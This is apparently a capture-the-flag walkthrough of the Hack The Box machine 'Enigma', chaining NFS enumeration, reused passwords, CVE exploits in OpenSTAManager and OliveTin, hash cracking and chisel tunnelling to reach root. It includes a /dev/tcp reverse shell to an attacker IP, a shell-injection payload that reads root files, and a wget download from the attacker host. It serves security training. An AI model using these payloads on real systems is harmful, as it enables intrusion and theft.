# Enigma — Hack The Box

**OS:** Linux  
**Difficulty:** Easy  
**IP:** 10.129.X.X  

---

## Summary

Enigma is an Easy Linux machine with a complex multi-stage attack chain. Initial enumeration discovers **NFS exports** containing an onboarding document with a default password. This password works for two users on a **Roundcube webmail** instance, where an email reveals credentials for **OpenSTAManager** (a CRM application). Exploiting **CVE-2025-69212** (command injection in P7M file processing) gives a shell as `www-data`. Database credentials lead to a MySQL hash for user `haris`, cracked with `john`. SSH is locked to public key authentication, so `su` is used instead. As `haris`, **chisel port forwarding** exposes an internal **OliveTin** service running as root. **CVE-2026-27626** (command injection in OliveTin's password argument type) provides root access.

---

## Attack Chain

```
Nmap Scan → SSH(22), HTTP(80), Mail(110/143/993/995), NFS(111/2049)
  → NFS export: /srv/nfs/onboarding → default password Enigma2024!
    → Roundcube webmail → kevin:Enigma2024! / sarah:Enigma2024!
      → Sarah's email reveals OpenSTAManager creds: admin:Ne3s4rtars78s
        → CVE-2025-69212: Command injection → www-data shell
          → DB config: brollin:Fri3nds@9099 → MySQL
            → haris hash → john crack → bestfriends
              → su haris (SSH is publickey-only) → user flag
                → chisel port forward 1337 → OliveTin (runs as root)
                  → CVE-2026-27626: Command injection in db_pass → root
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH (publickey only) |
| 80 | HTTP | nginx |
| 110 | POP3 | Dovecot |
| 143 | IMAP | Dovecot |
| 993 | IMAPS | Dovecot |
| 995 | POP3S | Dovecot |
| 111 | RPCBind | NFS related |
| 2049 | NFS | Network File System |

Multiple services: web, mail (Dovecot), and NFS.

### NFS Enumeration

```bash
showmount -e 10.129.X.X
# Export: /srv/nfs/onboarding *
```

The `*` means the export is available to anyone (no host restrictions).

```bash
sudo mount -t nfs 10.129.X.X:/srv/nfs/onboarding /mnt/enigma
ls /mnt/enigma
```

The onboarding directory contains a document revealing the default password: **`Enigma2024!`**

### Virtual Hosts Setup

```bash
echo "10.129.X.X enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts
```

---

## Step 1 — Webmail Reconnaissance (Roundcube)

Navigate to `http://mail001.enigma.htb` — a Roundcube webmail instance.

The default password from the NFS onboarding document works for multiple users:

| Username | Password | Result |
|----------|----------|--------|
| kevin | Enigma2024! | Login successful |
| sarah | Enigma2024! | Login successful — contains important email |

In Sarah's inbox, an email reveals credentials for the OpenSTAManager CRM:
```
Username: admin
Password: Ne3s4rtars78s
```

---

## Step 2 — OpenSTAManager Exploitation (CVE-2025-69212)

Navigate to `http://support_001.enigma.htb` — an OpenSTAManager instance (version 2.9.8).

**CVE-2025-69212** — OS Command Injection in P7M file processing. OpenSTAManager processes digitally signed P7M files and passes filenames to a shell command without proper sanitization.

```bash
python3 exploit.py \
  -t http://support_001.enigma.htb \
  -u admin \
  -p Ne3s4rtars78s \
  --reverse-shell KALI_IP 5555
```

On Kali:
```bash
nc -lvnp 5555
```

Shell received as **www-data**.

---

## Step 3 — Lateral Movement: www-data → haris

### Database Credentials

```bash
cat /var/www/html/openstamanager/config.inc.php
```

Output:
```php
db_username = 'brollin'
db_password = 'Fri3nds@9099'
```

### MySQL Hash Extraction

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SELECT username, password FROM zz_users;"
```

Output:
```
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$...                                                   |
| haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |
+----------+--------------------------------------------------------------+
```

The hash is **bcrypt** (`$2y$` prefix).

### Hash Cracking with John

Save the hash to a file and crack it:

```bash
echo '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' > haris.hash
john haris.hash --wordlist=/usr/share/wordlists/rockyou.txt
# Result: bestfriends
```

### su to haris

SSH is configured for **publickey authentication only** — password login is disabled. However, `su` works from an existing shell:

```bash
# Upgrade to a proper TTY first (required for su)
python3 -c 'import pty; pty.spawn("/bin/bash")'

su - haris
# Password: bestfriends

cat ~/user.txt
```

**Why TTY upgrade is needed:** `su` requires a TTY (terminal) to prompt for a password. A raw reverse shell has no TTY. `python3 pty.spawn` creates a pseudo-terminal inside the shell, enabling `su`, `sudo`, and other interactive commands.

---

## Step 4 — Internal Service Discovery

```bash
ss -tlnp
```

This reveals an internal service on `127.0.0.1:1337` — not accessible from outside.

```bash
ps aux | grep olive
# Shows OliveTin running as root
```

**OliveTin** is a web-based interface for running predefined shell commands. It is running as **root** and listening only on localhost:1337.

---

## Step 5 — Port Forwarding with Chisel

To access the internal OliveTin service from the attacker machine, use chisel for port forwarding:

**On Kali (server mode):**
```bash
chisel server -p 8888 --reverse
```

**On Enigma as haris (client mode):**
```bash
# Transfer chisel to target first
wget http://KALI_IP:8080/chisel -O /tmp/chisel
chmod +x /tmp/chisel

/tmp/chisel client KALI_IP:8888 R:1337:127.0.0.1:1337
```

Now access OliveTin at `http://127.0.0.1:1337` from the attacker's browser.

### Understanding Chisel

Chisel creates encrypted tunnels over HTTP. The `R:1337:127.0.0.1:1337` syntax means:
- `R` — reverse tunnel (target connects back to attacker)
- First `1337` — port to open on the attacker machine
- `127.0.0.1:1337` — the target's local service to forward

---

## Step 6 — Root via OliveTin (CVE-2026-27626)

### The Vulnerability

OliveTin's web interface has a "Backup Database" action with a `db_pass` field of type `password`. **CVE-2026-27626** — OliveTin (versions ≤ 3000.10.0) does not sanitize `password`-type argument values before passing them to the shell command.

The underlying command template:
```bash
mysqldump -u backup_svc -p'{{ db_pass }}' production > /opt/backups/backup.sql
```

### Exploitation

Enter this payload in the `db_pass` field:

```
'; cp /root/root.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt; echo '
```

The resulting command becomes:
```bash
mysqldump -u backup_svc -p''; cp /root/root.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt; echo '' production > /opt/backups/backup.sql
```

The single quote closes the password argument. The semicolon starts a new command. The exploit copies the root flag to a world-readable location.

```bash
cat /tmp/flag.txt
# 4b766439047523fa5270dca3c64e31da
```

For a full root shell instead:
```bash
# Payload in db_pass:
'; bash -c "bash -i >& /dev/tcp/KALI_IP/6666 0>&1"; echo '
```

---

## Flags

| Flag | Value | Method |
|------|-------|--------|
| user.txt | *(in /home/haris/user.txt)* | NFS → webmail → OpenSTAManager CVE → DB → hash crack → su |
| root.txt | 4b766439047523fa5270dca3c64e31da | Chisel tunnel → OliveTin CVE-2026-27626 → command injection |

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `showmount` | NFS export enumeration |
| `mount -t nfs` | Mount NFS shares |
| `john` + `rockyou.txt` | Bcrypt hash cracking |
| `chisel` | HTTP tunneling / port forwarding |
| `python3 pty.spawn` | TTY upgrade for su/sudo |
| `mysql` | Database enumeration |
| `ss -tlnp` | List internal listening services |

---

## CVEs

| CVE | Service | Description |
|-----|---------|-------------|
| CVE-2025-69212 | OpenSTAManager 2.9.8 | OS Command Injection via P7M file processing |
| CVE-2026-27626 | OliveTin ≤ 3000.10.0 | Command Injection via password argument type |

---

## Key Takeaways

- **NFS Enumeration** — Always run `showmount -e` when ports 111/2049 are open. NFS exports with `*` (everyone) access are a goldmine for initial information gathering. Mount and read everything
- **Password Reuse** — The default onboarding password worked for multiple mail accounts. In real environments, default passwords and password reuse are extremely common, especially in onboarding processes
- **su vs SSH** — When SSH is restricted to publickey authentication, you cannot SSH with a cracked password. But `su` works from any existing shell on the target, as long as you have a TTY. Always upgrade your shell with `python3 -c 'import pty; pty.spawn("/bin/bash")'` before attempting `su`
- **Internal Service Discovery** — After gaining access, always check for internal services with `ss -tlnp` or `netstat -tlnp`. Services on 127.0.0.1 are hidden from external scans but may have vulnerabilities
- **Chisel Port Forwarding** — Essential tool for accessing internal services. Use reverse mode (`R:`) when the target can reach you but you cannot reach the target's internal ports directly
- **Shell Injection via Quote Escaping** — When user input is placed inside single quotes in a shell command (`-p'INPUT'`), injecting `'` breaks out of the quoted context. This is the same principle as SQL injection but applied to shell commands
- **Multi-Stage Chains** — Real-world compromises often involve 5+ steps. Each step provides just enough access to reach the next vulnerability. Practice mapping out the full chain
